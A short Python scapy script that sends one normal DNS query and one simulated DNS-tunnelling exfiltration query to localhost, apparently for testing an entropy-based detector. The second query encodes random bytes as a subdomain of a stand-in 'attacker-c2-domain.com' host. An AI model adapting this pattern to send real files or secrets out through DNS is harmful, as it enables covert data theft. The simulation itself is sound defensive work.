import os
import time
from scapy.all import IP, UDP, DNS, DNSQR, send

def simulate_dns_tunneling():
    # 1. Target Configuration
    target_ip = "127.0.0.1"  # Replace with your Windows vEthernet IP if testing cross-platform
    target_port = 53         # Standard DNS Port

    # --- PACKET 1: Normal, Predictable DNS Request (Low Entropy) ---
    # Standard website domain names naturally use structured text syllables
    normal_domain = "://google.com"
    
    # Layer 3 (IP) -> Layer 4 (UDP) -> Layer 7 (DNS with standard Query Record)
    normal_packet = (
        IP(dst=target_ip) / 
        UDP(sport=53535, dport=target_port) / 
        DNS(rd=1, qd=DNSQR(qname=normal_domain))
    )
    
    print(f"Sending benign DNS request for: {normal_domain}...")
    send(normal_packet, verbose=False)
    time.sleep(2)

    # --- PACKET 2: Malicious DNS Tunnel Exfiltration (High Entropy) ---
    # Attackers convert raw data/files into random hex or base64 strings
    # We generate 32 completely random bytes and convert them to a clean text string
    stolen_encrypted_data = os.urandom(16).hex() 
    malicious_subdomain = f"{stolen_encrypted_data}.attacker-c2-domain.com"

    malicious_packet = (
        IP(dst=target_ip) / 
        UDP(sport=53535, dport=target_port) / 
        DNS(rd=1, qd=DNSQR(qname=malicious_subdomain))
    )
    
    print(f"Sending malicious exfiltration DNS request for: {malicious_subdomain}...")
    send(malicious_packet, verbose=False)

if __name__ == "__main__":
    simulate_dns_tunneling()
